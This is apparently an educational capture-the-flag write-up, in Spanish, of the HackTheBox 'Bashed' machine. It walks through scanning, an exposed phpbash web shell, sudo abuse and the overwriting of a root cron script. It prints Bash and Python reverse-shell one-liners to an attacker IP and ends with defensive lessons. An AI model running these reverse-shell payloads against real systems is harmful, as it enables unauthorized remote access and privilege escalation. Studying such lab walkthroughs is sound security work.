# Bashed — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-bashed.svg" width="100%" alt="Bashed">

**Dificultad:** Fácil | **SO:** Linux | **Fecha:** 29/12/2026 | **Autor:** krinoxx | **Plataforma:** [Bashed (HackTheBox)](https://app.hackthebox.com/machines/Bashed)

Máquina fácil de HackTheBox en la que un directorio de desarrollo olvidado expone **phpbash**, una web shell en PHP, dando acceso directo como `www-data`. Desde ahí, una entrada de `sudo` mal configurada permite pasar al usuario `scriptmanager`, propietario de un script Python que se ejecuta periódicamente con privilegios de root. Sobrescribiendo ese script con una reverse shell se obtiene ejecución como `root`.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`), sin resolución de DNS (`-n`) y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.9.3 -oG allPorts
```

Solo aparece abierto el puerto **80/tcp**. No hay SSH expuesto, así que todo el camino de entrada tendrá que pasar por el servicio web. Con esa información se lanza un escaneo de versiones y scripts por defecto (`-sCV`) dirigido a ese puerto.

#### Captura 02 — nmap -sCV dirigido al puerto 80

<img src="capturas/02-nmap-targeted.png" width="100%">

```
nmap -sCV -p80 10.129.9.3 -oN targeted
```

El resultado confirma **Apache httpd 2.4.18 (Ubuntu)** y un título de página, "Arrexel's Development Site", que sugiere un sitio de desarrollo con contenido adicional más allá de la raíz.

## Enumeración web

La raíz del sitio es un blog de adorno con entradas sobre herramientas del autor, entre ellas una llamada **phpbash**, descrita como una utilidad de pentesting que el propio autor dice haber probado "en este mismo servidor".

#### Captura 03 — Página principal "Arrexel's Development Site", con una entrada sobre la herramienta phpbash

<img src="capturas/03-web-root.png" width="100%">

Esa pista es suficientemente concreta como para buscar directamente el directorio donde podría estar alojada esa herramienta. Se lanza un fuzzing de directorios con `ffuf` contra la raíz del sitio.

#### Captura 04 — ffuf contra la raíz con el diccionario DirBuster medium

<img src="capturas/04-ffuf-dirs.png" width="100%">

```
ffuf -u http://10.129.9.3/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -ic -c -t 100
```

Entre los directorios encontrados (`images`, `uploads`, `php`, `css`, `js`, `fonts`) destaca **`dev`**, que encaja con el nombre del blog ("Development Site") y con la pista de la entrada sobre phpbash. Al navegar a ese directorio, Apache muestra el listado porque no hay un índice por defecto.

#### Captura 05 — Listado de /dev/ mostrando phpbash.php y phpbash.min.php

<img src="capturas/05-index-dev.png" width="100%">

Ahí aparecen expuestos los dos archivos de la herramienta mencionada en el blog: `phpbash.php` y `phpbash.min.php`.

## Acceso inicial

phpbash es una web shell: una interfaz en el navegador que ejecuta comandos directamente en el servidor. Al abrir `phpbash.php`, se obtiene una consola interactiva en el contexto del usuario del servidor web.

#### Captura 06 — /dev/phpbash.php ejecutando whoami, devuelve www-data

<img src="capturas/06-phpbash-shell.png" width="100%">

La ejecución de comandos a través de la interfaz web confirma acceso como `www-data`. Para trabajar con una shell más cómoda que la caja de texto del navegador, se lanza desde phpbash una reverse shell clásica en Bash hacia un listener local, y como alternativa (por si la primera no sobrevive) un one-liner en Python que hace lo mismo mediante sockets.

#### Captura 07 — Comandos de reverse shell lanzados desde phpbash (Bash y Python)

<img src="capturas/07-reverse-shell-cmds.png" width="100%">

```
bash -i >& /dev/tcp/10.10.15.114/443 0>&1
bash -c 'bash -i >& /dev/tcp/10.10.15.114/443 0>&1'
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.15.114",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Con un listener de `netcat` a la escucha en el puerto 443 se recibe la conexión, confirmando una shell interactiva como `www-data`.

#### Captura 08 — Listener de netcat recibiendo la conexión; whoami devuelve www-data

<img src="capturas/08-nc-listener-wwwdata.png" width="100%">

```
nc -nlvp 443
```

Ya con shell estable, se comprueban los permisos de `sudo` del usuario actual con `sudo -l`.

#### Captura 09 — sudo -l muestra que www-data puede ejecutar como scriptmanager sin contraseña

<img src="capturas/09-sudo-l.png" width="100%">

```
sudo -l
```

La entrada de sudoers permite a `www-data` ejecutar `ALL` como el usuario `scriptmanager` sin contraseña (`(scriptmanager : scriptmanager) NOPASSWD: ALL`). Se usa directamente para abrir una sesión completa como ese usuario.

```
sudo -u scriptmanager -i
```

## Escalada de privilegios

Como `scriptmanager`, se explora el sistema de archivos en busca de algo propio de ese usuario.

#### Captura 10 — ls -la de / y del directorio scripts, propiedad de scriptmanager

<img src="capturas/10-ls-scripts.png" width="100%">

```
ls -la
cd scripts
ls
```

El directorio `/scripts` pertenece a `scriptmanager` y contiene `test.py` y `test.txt`. El contenido del script es trivial: abre `test.txt` y escribe en él un texto fijo.

#### Captura 11 — Contenido de test.py y sobrescritura con un payload de reverse shell

<img src="capturas/11-test-py-overwrite.png" width="100%">

```
cat test.py
```
```python
f = open("test.txt", "w")
f.write("testing 123!")
f.close
```

Que `test.txt` tenga una marca de tiempo reciente sugiere que `test.py` se ejecuta periódicamente mediante una tarea programada, muy probablemente con privilegios de `root` (de ahí el nombre `scriptmanager` y el permiso de sudo sobre `ALL` concedido solo para interactuar con esta tarea). Se sobrescribe el script con un payload en Python que abre una reverse shell, confiando en que la próxima ejecución automática la dispare con privilegios más altos.

```
echo 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.15.114",443));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])' > /scripts/test.py
```

Con un nuevo listener de `netcat` a la espera, la tarea programada ejecuta el script modificado y la conexión llega con privilegios de `root`.

#### Captura 12 — Listener recibiendo la conexión como root y lectura de root.txt

<img src="capturas/12-root-shell.png" width="100%">

```
nc -nlvp 443
whoami
cd /
cat root/root.txt
```

`whoami` confirma `root`, y la lectura de `root.txt` cierra la máquina.

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Un blog o página de "desarrollo" que menciona herramientas por su nombre es una pista directa para el fuzzing: antes de lanzar un diccionario genérico, vale la pena mirar qué nombres propios aparecen en el contenido visible.
- Un listado de directorio sin índice por defecto expone a veces archivos que nunca debieron quedar accesibles (como una web shell de pruebas olvidada en producción).
- `sudo -l` es, de nuevo, el primer comando tras obtener cualquier shell: revela rutas de escalada explícitas sin necesidad de buscar exploits.
- Cuando un usuario tiene scripts propios en una ruta reconocible junto con permisos de sudo relacionados, es razonable sospechar una tarea programada (cron) que los ejecuta con privilegios mayores, y que sobrescribir el script es la vía de explotación.

### Desde el punto de vista del defensor

- No dejar nunca una web shell de pruebas (ni ninguna herramienta similar) accesible en un servidor expuesto, ni siquiera "solo para pentesting interno"; si existió, debe eliminarse antes de pasar a producción.
- Desactivar el listado de directorios (`Options -Indexes` en Apache) para que una carpeta sin índice no revele sus archivos internos.
- Evitar entradas de `sudoers` que concedan `NOPASSWD: ALL` sobre un usuario, aunque sea uno de propósito específico como `scriptmanager`; limitar el permiso al comando exacto necesario.
- Proteger los scripts que se ejecutan mediante tareas programadas con privilegios elevados: deben pertenecer y ser escribibles únicamente por el usuario que los ejecuta (en este caso, root), nunca por el usuario de servicio que los "gestiona".
- Auditar periódicamente las tareas cron del sistema y los permisos de los directorios que invocan, para detectar scripts escribibles por usuarios de menor privilegio.

---

*Writeup educativo en entorno controlado.*
